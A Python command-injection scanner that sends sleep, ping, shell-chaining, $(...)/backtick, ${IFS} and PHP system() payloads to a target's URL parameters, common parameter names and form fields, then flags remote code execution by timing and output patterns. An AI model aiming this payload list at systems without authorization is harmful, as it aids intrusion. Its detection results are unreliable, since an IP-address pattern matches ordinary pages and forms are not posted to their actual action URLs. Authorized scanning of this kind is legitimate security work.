#!/usr/bin/env python3
"""
RCE Detection Testing Tool
For authorized security testing only
"""

import requests
import sys
import time
import re
from urllib.parse import urljoin

class RCETester:
    def __init__(self, target_url, timeout=10, verbose=False):
        self.target_url = target_url
        self.timeout = timeout
        self.verbose = verbose
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'RCE-Tester (Authorized Security Scan)'
        })
    
    def log(self, message, level="INFO"):
        if self.verbose or level == "ERROR":
            print(f"[{level}] {message}")
    
    def test_parameter(self, param_name, param_value, method="GET"):
        """Test a single parameter for RCE"""
        
        # RCE test payloads (time-based detection)
        payloads = [
            # Linux/Unix commands
            ("sleep", "sleep 5", 5),
            ("ping", "ping -c 4 127.0.0.1", 4),
            ("wget", "wget --timeout=5 http://127.0.0.1:9999", None),
            ("curl", "curl --max-time 5 http://127.0.0.1:9999", None),
            
            # Windows commands
            ("ping_win", "ping -n 5 127.0.0.1", 5),
            ("timeout", "timeout /t 5", 5),
            
            # Command chaining
            ("semicolon", "127.0.0.1; sleep 5", 5),
            ("pipe", "127.0.0.1 | sleep 5", 5),
            ("double_pipe", "127.0.0.1 || sleep 5", 5),
            ("ampersand", "127.0.0.1 & sleep 5", 5),
            ("double_ampersand", "127.0.0.1 && sleep 5", 5),
            ("subshell", "$(sleep 5)", 5),
            ("backticks", "`sleep 5`", 5),
            
            # Environment variable expansion
            ("env_expand", "${IFS}sleep${IFS}5", 5),
            
            # PHP-specific (if target is PHP)
            ("php_exec", "<?php system('sleep 5'); ?>", 5),
            ("php_backticks", "<?php `sleep 5`; ?>", 5),
            ("php_shell_exec", "<?php echo shell_exec('sleep 5'); ?>", 5),
        ]
        
        for payload_name, payload, expected_delay in payloads:
            self.log(f"Testing {param_name} with {payload_name} payload: {payload}")
            
            try:
                start_time = time.time()
                
                if method.upper() == "GET":
                    params = {param_name: payload}
                    response = self.session.get(
                        self.target_url, 
                        params=params, 
                        timeout=self.timeout + (expected_delay or 0)
                    )
                elif method.upper() == "POST":
                    data = {param_name: payload}
                    response = self.session.post(
                        self.target_url, 
                        data=data, 
                        timeout=self.timeout + (expected_delay or 0)
                    )
                else:
                    self.log(f"Unsupported method: {method}", "ERROR")
                    return
                
                elapsed_time = time.time() - start_time
                
                # Detect RCE based on response time
                if expected_delay and elapsed_time >= expected_delay * 0.8:
                    self.log(f"⚠️  POTENTIAL RCE DETECTED in {param_name}!", "ALERT")
                    self.log(f"   Payload: {payload}")
                    self.log(f"   Response time: {elapsed_time:.2f}s (expected ~{expected_delay}s)")
                    return True
                
                # Check response for command output
                if response.text:
                    # Look for common command output patterns
                    indicators = [
                        r'root:.*:0:0:',  # /etc/passwd pattern
                        r'uid=\d+\(',     # id command output
                        r'Directory of',   # Windows dir output
                        r'[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+',  # IP addresses
                    ]
                    
                    for pattern in indicators:
                        if re.search(pattern, response.text, re.IGNORECASE):
                            self.log(f"⚠️  POTENTIAL RCE DETECTED in {param_name}!", "ALERT")
                            self.log(f"   Payload: {payload}")
                            self.log(f"   Output indicator found: {pattern}")
                            return True
                
            except requests.Timeout:
                if expected_delay:
                    self.log(f"⚠️  POTENTIAL RCE DETECTED in {param_name} (timeout)!", "ALERT")
                    self.log(f"   Payload: {payload}")
                    return True
                else:
                    self.log(f"Request timeout for {param_name}")
            
            except Exception as e:
                self.log(f"Error testing {param_name}: {str(e)}", "ERROR")
        
        return False
    
    def scan_common_params(self):
        """Scan common parameter names"""
        common_params = [
            'cmd', 'command', 'exec', 'execute', 'system', 'shell', 
            'ping', 'ip', 'host', 'url', 'path', 'dir', 'file',
            'input', 'data', 'address', 'domain', 'target', 'destination',
            'code', 'script', 'command', 'function', 'run', 'eval'
        ]
        
        for param in common_params:
            self.log(f"Testing common parameter: {param}")
            if self.test_parameter(param, f"test; {param}"):
                return True
        return False
    
    def test_all_inputs(self):
        """Test all input fields by parsing HTML forms"""
        try:
            response = self.session.get(self.target_url, timeout=self.timeout)
            
            # Simple form detection (could be enhanced with BeautifulSoup)
            form_pattern = r'<form[^>]*>.*?</form>'
            input_pattern = r'<(?:input|textarea|select)[^>]*name=["\']([^"\']+)["\'][^>]*>'
            
            forms = re.findall(form_pattern, response.text, re.DOTALL | re.IGNORECASE)
            
            for form in forms:
                inputs = re.findall(input_pattern, form, re.IGNORECASE)
                for input_name in inputs:
                    if self.test_parameter(input_name, "test", "POST"):
                        return True
                        
        except Exception as e:
            self.log(f"Error parsing forms: {str(e)}", "ERROR")
        
        return False
    
    def run_full_scan(self):
        """Run complete RCE detection scan"""
        self.log(f"Starting RCE scan on {self.target_url}")
        self.log("=" * 50)
        
        # Test URL parameters
        self.log("Testing URL parameters...")
        if "?" in self.target_url:
            base_url = self.target_url.split("?")[0]
            params = self.target_url.split("?")[1].split("&")
            for param in params:
                param_name = param.split("=")[0]
                if self.test_parameter(param_name, "test_value"):
                    return True
        
        # Test common parameters
        self.log("\nTesting common parameter names...")
        if self.scan_common_params():
            return True
        
        # Test form inputs
        self.log("\nTesting form inputs...")
        if self.test_all_inputs():
            return True
        
        self.log("\n✓ No RCE vulnerabilities detected in basic tests")
        self.log("Note: This doesn't guarantee the target is secure!")
        return False

def main():
    if len(sys.argv) < 2:
        print("Usage: python rce_tester.py <target_url> [--verbose]")
        print("Example: python rce_tester.py http://testphp.vulnweb.com/artists.php?artist=1")
        sys.exit(1)
    
    target = sys.argv[1]
    verbose = "--verbose" in sys.argv or "-v" in sys.argv
    
    print("\n⚠️  RCE Detection Tool - For Authorized Testing Only ⚠️\n")
    print(f"Target: {target}")
    print("Press Ctrl+C to abort\n")
    
    try:
        tester = RCETester(target, timeout=10, verbose=verbose)
        if tester.run_full_scan():
            print("\n❌ RCE VULNERABILITY DETECTED!")
            print("Please investigate and patch immediately.")
            sys.exit(1)
        else:
            print("\n✅ No RCE vulnerabilities detected in this scan.")
            sys.exit(0)
            
    except KeyboardInterrupt:
        print("\n\nScan interrupted by user")
        sys.exit(1)
    except Exception as e:
        print(f"\nError: {str(e)}")
        sys.exit(1)

if __name__ == "__main__":
    main()
